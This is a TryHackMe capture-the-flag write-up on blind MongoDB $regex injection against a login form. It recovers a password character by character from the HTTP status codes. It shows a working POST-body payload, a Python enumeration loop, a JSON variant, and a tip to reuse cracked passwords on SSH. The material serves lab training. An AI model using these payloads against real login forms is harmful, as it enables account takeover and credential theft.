# NoSQL Blind Injection — `$regex` Password Enumeration

**Platform:** TryHackMe · **Vuln:** MongoDB `$regex` operator injection on a login form

## Idea
No direct password dump. Send a regex and read the answer from the HTTP status:
- `302` (redirect to dashboard) = regex matched → char correct
- `200` (stays on login) = wrong char

Payload in the POST body:
```
user=john&pass[$regex]=^a.*&remember=on
```

## The infinite-loop trap (Endlosschleife)
Using a trailing `.*` (`^<prefix>.*`) matches **anything**, so every candidate
returns 302 and the `while True` loop never stops. Fix: drop `.*` and detect
completion with an end-anchor test `^<password>$`, plus a length cap.

## Working script
See `nosql_regex_enum.py` (delivered separately). Core loop:
```python
for _ in range(MAX_LEN):
    if password and matches(f"^{password}$"):   # exact match = done
        break
    for c in CHARS:
        if matches(f"^{password}{c}"):           # no .*  -> next char only
            password += c; break
```

## Notes
- If the app returns 302 for *everything*, the regex isn't being applied —
  confirm injection in Burp Repeater (`^ZZZZZ` should give 200).
- Some endpoints need JSON (`pass: {"$regex": ...}`) instead of form data.
- Reuse found passwords against SSH for other users (password reuse hint).

---

<div align="center">

**Author / Gresa Hisa**

</div>
